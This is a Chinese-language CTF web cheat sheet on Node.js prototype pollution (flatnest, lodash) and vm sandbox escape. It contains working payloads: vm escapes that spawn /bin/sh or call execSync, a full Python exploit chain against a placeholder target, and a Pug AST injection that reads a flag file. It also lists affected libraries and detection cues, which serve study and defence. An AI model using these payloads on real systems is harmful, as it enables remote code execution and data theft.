# CTF Web - Node.js 原型链污染与 VM 逃逸

## 目录
- [原型链污染基础](#prototype-pollution-basics)
  - [常见利用向量](#common-vectors)
  - [已知存在漏洞的库](#known-vulnerable-libraries)
- [flatnest 循环引用绕过 (CVE-2023-26135)](#flatnest-circular-reference-bypass-cve-2023-26135)
- [Gadget：通过原型链读取库设置](#gadget-library-settings-via-prototype-chain)
- [Node.js VM 沙箱逃逸](#nodejs-vm-sandbox-escape)
  - [兼容 ESM 的逃逸 (CVE-2025-61927)](#esm-compatible-escape-cve-2025-61927)
  - [CommonJS 逃逸](#commonjs-escape)
  - [为什么 `document.write` 对 Happy-DOM 很重要](#why-documentwrite-matters-for-happy-dom)
- [完整利用链：从原型链污染到 VM 逃逸 RCE (4llD4y)](#full-chain-prototype-pollution-to-vm-escape-rce-4lld4y)
- [Lodash 原型链污染到 Pug AST 注入 (VuwCTF 2025)](#lodash-prototype-pollution-to-pug-ast-injection-vuwctf-2025)
- [受影响的库](#affected-libraries)
- [检测](#detection)

---

## 原型链污染基础

JavaScript 对象继承自 `Object.prototype`。污染它会影响所有对象：
```javascript
Object.prototype.isAdmin = true;
const user = {};
console.log(user.isAdmin); // true
```

### 常见利用向量
```json
{"__proto__": {"isAdmin": true}}
{"constructor": {"prototype": {"isAdmin": true}}}
{"a.__proto__.isAdmin": true}
```

### 已知存在漏洞的库
- `flatnest` (CVE-2023-26135) — 利用循环引用绕过 `nest()`
- `merge`、`lodash.merge`（旧版本）、`deep-extend`、`qs`（旧版本）

---

## flatnest 循环引用绕过 (CVE-2023-26135)

**漏洞：** `insert()` 会拦截 `__proto__`/`constructor`，但 `seek()`（用于解析 `[Circular (path)]` 值）完全没有这类检查。

**代码流程：**
1. `nest(obj)` 遍历各个键
2. 值匹配 `[Circular (path)]` → 调用 `seek(nested, path)`
3. `seek()` 可自由遍历 `constructor.prototype` → 返回 `Object.prototype`
4. 后续的键会直接写入 `Object.prototype`

**利用：**
```json
POST /config
{
  "x": "[Circular (constructor.prototype)]",
  "x.settings.enableJavaScriptEvaluation": true
}
```

**注意：** 1.0.1 的“修复”只防护了 `insert()`，并未防护 `seek()`。实际上完全未修复。

---

## Gadget：通过原型链读取库设置

**模式：** 库从 options 对象读取可选设置。调用方未提供 settings → 沿原型链回退到 `Object.prototype`。

**Happy-DOM 示例（v20.x）：**
```javascript
// Window constructor:
constructor(options) {
  const browser = new DetachedBrowser(BrowserWindow, {
    settings: options?.settings  // options = { console }, no own 'settings'
    // With pollution: Object.prototype.settings = { enableJavaScriptEvaluation: true }
  });
}
```

---

## Node.js VM 沙箱逃逸

**`vm` 并不是安全边界。** 跨边界传递的对象仍保留对宿主上下文的引用。

### 兼容 ESM 的逃逸 (CVE-2025-61927)
```javascript
const ForeignFunction = this.constructor.constructor;
const proc = ForeignFunction("return globalThis.process")();
const spawnSync = proc.binding("spawn_sync");
const result = spawnSync.spawn({
  file: "/bin/sh",
  args: ["/bin/sh", "-c", "cat /flag*"],
  stdio: [
    { type: "pipe", readable: true, writable: false },
    { type: "pipe", readable: false, writable: true },
    { type: "pipe", readable: false, writable: true }
  ]
});
const output = Buffer.from(result.output[1]).toString();
```

### CommonJS 逃逸
```javascript
const ForeignFunction = this.constructor.constructor;
const proc = ForeignFunction("return process")();
const result = proc.mainModule.require("child_process").execSync("id").toString();
```

### 为什么 `document.write` 对 Happy-DOM 很重要
`document.write()` 创建解析器时带有 `evaluateScripts: true` → 脚本不会被打上 `disableEvaluation` 标记。仅剩的检查是 `browserSettings.enableJavaScriptEvaluation`（可通过原型链污染绕过）。

---

## 完整利用链：从原型链污染到 VM 逃逸 RCE (4llD4y)

**架构：**
1. 污染 `Object.prototype.settings`，在 Happy-DOM 中启用 JS 执行
2. 提交包含 `<script>` 的 HTML，通过 `document.write()`（会设置 `evaluateScripts: true`）
3. 脚本在 VM 中执行，通过 `this.constructor.constructor` 逃逸，获得 RCE

**完整利用：**
```python
import requests
TARGET = "http://target:3000"

# Step 1: Pollution via flatnest circular reference
pollution = {
    "x": "[Circular (constructor.prototype)]",
    "x.settings.enableJavaScriptEvaluation": True,
    "x.settings.suppressInsecureJavaScriptEnvironmentWarning": True
}
requests.post(f"{TARGET}/config", json=pollution)

# Step 2: RCE via VM escape in rendered HTML
rce_script = """
const F = this.constructor.constructor;
const proc = F("return globalThis.process")();
const s = proc.binding("spawn_sync");
const r = s.spawn({
  file: "/bin/sh", args: ["/bin/sh", "-c", "cat /flag*"],
  stdio: [{type:"pipe",readable:true,writable:false},
          {type:"pipe",readable:false,writable:true},
          {type:"pipe",readable:false,writable:true}]
});
document.title = Buffer.from(r.output[1]).toString();
"""
r = requests.post(f"{TARGET}/render", json={"html": f"<script>{rce_script}</script>"})
print(r.text.split("<title>")[1].split("</title>")[0])
```

---

---

## Lodash 原型链污染到 Pug AST 注入 (VuwCTF 2025)

**漏洞版本：** Lodash < 4.17.5 的 `_.merge()` 允许通过 `constructor.prototype` 进行原型链污染。

**Pug 模板引擎 gadget：** Pug 会在 AST 节点上查找 `block` 属性。如果节点自身没有 `block`，JS 会遍历原型链 → 找到被污染的 `Object.prototype.block`。

**Payload：**
```json
{
  "constructor": {
    "prototype": {
      "block": {
        "type": "Text",
        "line": "1;pug_html+=global.process.mainModule.require('fs').readFileSync('/app/flag.txt').toString();//",
        "val": "x"
      }
    }
  },
  "word": "exploit"
}
```

**投递方式：** 对 JSON 做 Base64 编码，以 `?data=<encoded>` 发送。

**工作原理：**
1. 对用户输入调用 `_.merge()`，将 `Object.prototype.block` 设置为恶意 AST 节点
2. Pug 模板编译时检查每个节点上的 `node.block`
3. 自身没有 `block` 的节点会从原型继承 → 找到注入的 Text 节点
4. `type: "Text"` 搭配 `line:` payload 会在模板编译期间注入代码
5. 代码在服务端执行，读取 flag

**检测：** `lodash` < 4.17.5 出现在 `package.json` 中 + Pug/Jade 模板引擎。

---

## 受影响的库
- **happy-dom** < 20.0.0（默认启用 JS 执行），20.x+（若通过污染重新启用）
- **vm2**（已弃用）
- **realms-shim**
- **lodash** < 4.17.5（`_.merge()` 原型链污染）

## 检测
- `flatnest` 出现在 `package.json` 中 + 端点对用户输入调用 `nest()`
- `happy-dom` 或 `jsdom` 渲染用户可控的 HTML
- 任何 `vm.runInContext`、`vm.Script` 的使用
